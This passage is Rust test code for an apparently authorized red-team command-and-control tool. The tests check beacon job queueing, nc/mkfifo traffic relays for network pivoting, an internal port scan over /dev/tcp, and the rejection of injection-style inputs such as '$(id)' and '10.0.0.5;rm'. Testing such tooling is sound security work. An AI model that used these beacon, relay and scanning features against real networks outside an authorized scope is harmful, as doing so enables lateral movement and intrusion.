        assert!(
            s.contains("22 80 443 445 3389 1433 3306 5985"),
            "the scan TCP-checks the common service ports"
        );
        assert!(s.contains("/dev/tcp"), "TCP check falls back to bash /dev/tcp");
        assert!(
            s.contains("lantern-internal-scan"),
            "the dispatcher recognizes the named scan command"
        );
        assert!(s.contains("lantern_internal_users()"));
        assert!(s.contains("smbclient"), "share enumeration degrades gracefully");
        assert!(s.contains("relay_dispatch()"), "relay forwarder is in the script");
        assert!(s.contains("mkfifo"), "relay pipes through fifos");
        assert!(s.contains("nc -l"), "relay listens with nc");
        assert!(
            s.contains("\"relay \"*)"),
            "the dispatcher recognizes the relay job form"
        );
        assert!(
            s.contains("relay.*.pid"),
            "uninstall kills running relays via pid files"
        );
    }

    #[test]
    fn beacon_pivot_rejects_hostile_relay_targets_and_ports() {
        let (_, ctx) = jobs_ctx("pivot-reject");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let tool = BeaconPivot;
            for bad in ["../evil", "a/b", "$(id)", "10.0.0.5;rm", ".hidden", "", "a..b"] {
                let err = tool
                    .execute(
                        json!({
                            "action": "relay",
                            "host": "ok-host",
                            "listen_port": 8443,
                            "target_host": bad,
                            "target_port": 445,
                            "authorization": "ERO-2026-114"
                        }),
                        &ctx,
                    )
                    .await
                    .unwrap_err();
                assert!(err.to_string().contains("target_host"), "{bad}: {err}");
            }
            for bad_port in [0u64, 65_536, 99_999] {
                let err = tool
                    .execute(
                        json!({
                            "action": "relay",
                            "host": "ok-host",
                            "listen_port": bad_port,
                            "target_host": "10.0.0.5",
                            "target_port": 445,
                            "authorization": "ERO-2026-114"
                        }),
                        &ctx,
                    )
                    .await
                    .unwrap_err();
                assert!(err.to_string().contains("listen_port"), "{bad_port}: {err}");
            }
            let err = tool
                .execute(
                    json!({
                        "action": "relay",
                        "host": "ok-host",
                        "listen_port": "not-a-port",
                        "target_host": "10.0.0.5",
                        "target_port": 445,
                        "authorization": "ERO-2026-114"
                    }),
                    &ctx,
                )
                .await
                .unwrap_err();
            assert!(err.to_string().contains("listen_port"), "{err}");
            let err = tool
                .execute(
                    json!({
                        "action": "relay",
                        "host": "ok-host",
                        "listen_port": 8443,
                        "target_host": "10.0.0.5",
                        "authorization": "ERO-2026-114"
                    }),
                    &ctx,
                )
                .await
                .unwrap_err();
            assert!(err.to_string().contains("target_port"), "{err}");
            assert_eq!(
                std::fs::read_dir(ctx.config.paths.root.join("beacon_jobs/ok-host/pending"))
                    .map(|rd| rd.count())
                    .unwrap_or(0),
                0,
                "no pivot job file was written for a rejected relay"
            );
        });
    }

    #[test]
    fn beacon_pivot_queues_relay_and_internal_scan_jobs() {
        let (config, ctx) = jobs_ctx("pivot-queue");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let tool = BeaconPivot;
            let relay = tool
                .execute(
                    json!({
                        "action": "relay",
                        "host": "prod-web-01",
                        "listen_port": 8443,
                        "target_host": "10.0.0.5",
                        "target_port": 445,
                        "authorization": "ERO-2026-114"
                    }),
                    &ctx,
                )
                .await
                .unwrap();
            let relay_id = relay
                .data
                .get("job_id")
                .and_then(|v| v.as_str())
                .unwrap()
                .to_string();
            let scan = tool
                .execute(
                    json!({
                        "action": "internal-scan",
                        "host": "prod-web-01",
                        "authorization": "ERO-2026-114"
                    }),
                    &ctx,
                )
                .await
                .unwrap();
            let scan_id = scan
                .data
                .get("job_id")
                .and_then(|v| v.as_str())
                .unwrap()
                .to_string();

            let pending = config.paths.root.join("beacon_jobs/prod-web-01/pending");
            let files: Vec<(String, String)> = std::fs::read_dir(&pending)
                .unwrap()
                .filter_map(|e| e.ok())
                .map(|e| {
                    let name = e.file_name().to_string_lossy().to_string();
                    let content = std::fs::read_to_string(e.path()).unwrap_or_default();
                    (name, content.trim().to_string())
                })
                .collect();
            assert_eq!(files.len(), 2, "one relay job and one scan job queued");
            let relay_entry = files
                .iter()
                .find(|(name, _)| name.starts_with(&relay_id))
                .expect("the relay job file carries the job id");
            let scan_entry = files
                .iter()
                .find(|(name, _)| name.starts_with(&scan_id))
                .expect("the scan job file carries the job id");
            assert_eq!(relay_entry.1, "relay 8443 10.0.0.5:445");
            assert_eq!(scan_entry.1, "lantern-internal-scan");

            let out = tool
                .execute(json!({"action": "list", "host": "prod-web-01"}), &ctx)
                .await
                .unwrap();
            let pending = out
                .data
                .get("pending")
                .and_then(|v| v.as_array())
                .unwrap();
            assert_eq!(pending.len(), 2);
            let cmds: Vec<&str> = pending
                .iter()
                .filter_map(|j| j.get("command").and_then(|v| v.as_str()))
                .collect();
            assert!(cmds.contains(&"relay 8443 10.0.0.5:445"));
            assert!(cmds.contains(&"lantern-internal-scan"));

            for missing_auth in [
                json!({"action": "relay", "host": "prod-web-01", "listen_port": 8443, "target_host": "10.0.0.5", "target_port": 445}),
                json!({"action": "internal-scan", "host": "prod-web-01"}),
            ] {
                let err = tool.execute(missing_auth, &ctx).await.unwrap_err();
                assert!(
                    err.to_string().contains("authorization"),
                    "pivot tasks without a mandate are rejected: {err}"
                );
            }
        });
    }

    #[test]
    fn beacon_relay_forwards_bytes_through_the_rendered_script() {
        let nc_ok = std::process::Command::new("sh")
            .arg("-c")
            .arg("command -v nc >/dev/null 2>&1 && command -v mkfifo >/dev/null 2>&1")
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        if !nc_ok {
            eprintln!("skipping relay loopback: nc or mkfifo unavailable on this host");
            return;
        }

        let root = std::env::temp_dir().join(format!("lantern-beacon-relay-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();

        let mut vars: HashMap<&str, String> = HashMap::new();
        vars.insert("COLLECTOR", "http://127.0.0.1:1".into());
        vars.insert("TOKEN", "lntn-relay-test".into());
        vars.insert("INTERVAL", "15".into());
        let script_path = root.join("beacon.sh");
        std::fs::write(&script_path, render(LINUX_BEACON, &vars)).unwrap();

        let listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let tport = listener.local_addr().unwrap().port();
        std::thread::spawn(move || {
            use std::io::{Read, Write};
            for _ in 0..5 {
                let Ok((mut sock, _)) = listener.accept() else {
                    break;
                };
                let mut buf = [0u8; 64];
                let n = sock.read(&mut buf).unwrap_or(0);
                if n > 0 {
                    let _ = sock.write_all(&buf[..n]);
                }
                let _ = sock.shutdown(std::net::Shutdown::Both);
            }
        });

        let lport = 20000 + (std::process::id() as u16 % 20000);
        use std::os::unix::process::CommandExt;
        let mut child = std::process::Command::new("sh")
            .arg(&script_path)
            .arg("relay")
            .arg(lport.to_string())
            .arg(format!("127.0.0.1:{tport}"))
            .env("HOME", &root)
            .process_group(0)
            .spawn()
            .unwrap();

        let mut stream = None;
        for _ in 0..80 {
            match std::net::TcpStream::connect(("127.0.0.1", lport)) {
                Ok(s) => {
                    stream = Some(s);
                    break;
                }
                Err(_) => std::thread::sleep(std::time::Duration::from_millis(100)),
            }
        }

        match stream {
            Some(mut s) => {
                use std::io::{Read, Write};
                s.set_read_timeout(Some(std::time::Duration::from_secs(5)))
                    .unwrap();
                s.write_all(b"pivot-ping").unwrap();
                let mut got = Vec::new();
                let mut buf = [0u8; 64];
                while got.len() < 10 {
                    match s.read(&mut buf) {
                        Ok(0) | Err(_) => break,
                        Ok(n) => got.extend_from_slice(&buf[..n]),
                    }
                }
                assert_eq!(got, b"pivot-ping", "bytes must pass through the relay");
            }
            None => panic!(
                "relay listener did not come up although nc and mkfifo are available"
            ),
        }

        let _ = std::process::Command::new("kill")
            .arg("-TERM")
            .arg(format!("-{}", child.id()))
            .status();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&root);
    }

    fn jobs_ctx(flow: &str) -> (std::sync::Arc<lantern_core::config::Config>, ToolCtx) {
        let root = std::env::temp_dir().join(format!("lantern-beacon-jobs-{flow}"));
        let _ = std::fs::remove_dir_all(&root);
        let mut config = lantern_core::config::Config::load().unwrap();
        config.paths = lantern_core::config::Paths::new(root);
        config.paths.ensure().unwrap();
        let config = std::sync::Arc::new(config);
        let db = std::sync::Arc::new(lantern_core::storage::Db::open(&config.paths.db()).unwrap());
        let budget = std::sync::Arc::new(lantern_core::budget::Budget::new(
            config.data_cap_bytes,
            0,
        ));
        let scope = std::sync::Arc::new(
            lantern_core::scope::Scope::parse("127.0.0.1, localhost").unwrap(),
        );
        let ctx = ToolCtx::new(config.clone(), db, budget, scope, Some(flow.into()), false)
            .unwrap();
        (config, ctx)
    }

    #[test]
    fn beacon_jobs_rejects_hostile_hosts_and_commands() {
        let (_, ctx) = jobs_ctx("reject");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let tool = BeaconJobs;
            for bad_host in ["../evil", "a/b", ".hidden", "a..b", ""] {
                let err = tool
                    .execute(
                        json!({
                            "action": "queue",
                            "host": bad_host,
                            "command": "whoami",
                            "authorization": "ERO-2026-114"
                        }),
                        &ctx,
                    )
                    .await
                    .unwrap_err();
                assert!(err.to_string().contains("host"), "{bad_host}: {err}");
            }
            let long_cmd = "x".repeat(300);
            for bad_cmd in ["a\nb", "a\rb", long_cmd.as_str()] {
                let err = tool
                    .execute(
                        json!({
                            "action": "queue",
                            "host": "ok-host",
                            "command": bad_cmd,
                            "authorization": "ERO-2026-114"
                        }),
                        &ctx,
                    )
                    .await
                    .unwrap_err();
                assert!(err.to_string().contains("command"), "{err}");
            }
            assert_eq!(
                std::fs::read_dir(ctx.config.paths.root.join("beacon_jobs/ok-host/pending"))
                    .map(|rd| rd.count())
                    .unwrap_or(0),
                0,
                "no job file was written for a rejected queue"
            );
        });
    }

    #[test]
    fn beacon_jobs_queue_writes_pending_and_list_reads_it_back() {
        let (config, ctx) = jobs_ctx("roundtrip");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let tool = BeaconJobs;
            let out = tool
                .execute(
                    json!({
                        "action": "queue",
                        "host": "prod-web-01",
                        "command": "whoami",
                        "authorization": "ERO-2026-114"
                    }),
                    &ctx,
                )
                .await
                .unwrap();
            let job_id = out
                .data
                .get("job_id")
                .and_then(|v| v.as_str())
                .unwrap()
                .to_string();
            let pending = config.paths.root.join("beacon_jobs/prod-web-01/pending");
            let files: Vec<_> = std::fs::read_dir(&pending)
                .unwrap()
                .filter_map(|e| e.ok())
                .collect();
            assert_eq!(files.len(), 1, "exactly one pending job file");
            assert!(
                files[0]
                    .file_name()
                    .to_string_lossy()
                    .starts_with(&job_id),
                "the filename carries the job id"
            );
            assert_eq!(
                std::fs::read_to_string(files[0].path()).unwrap(),
                "whoami"
            );

            let out = tool
                .execute(json!({"action": "list", "host": "prod-web-01"}), &ctx)
                .await
                .unwrap();
            let pending = out
                .data
                .get("pending")
                .and_then(|v| v.as_array())
                .unwrap();
            assert_eq!(pending.len(), 1);
            assert_eq!(
                pending[0].get("job_id").and_then(|v| v.as_str()),
                Some(job_id.as_str())
            );
            assert_eq!(
                pending[0].get("command").and_then(|v| v.as_str()),
                Some("whoami")
            );
            assert_eq!(
                out.data.get("sent").and_then(|v| v.as_array()).unwrap().len(),
                0
            );
            assert_eq!(
                out.data
                    .get("results")
                    .and_then(|v| v.as_array())
                    .unwrap()
                    .len(),
                0
            );
        });
    }
}
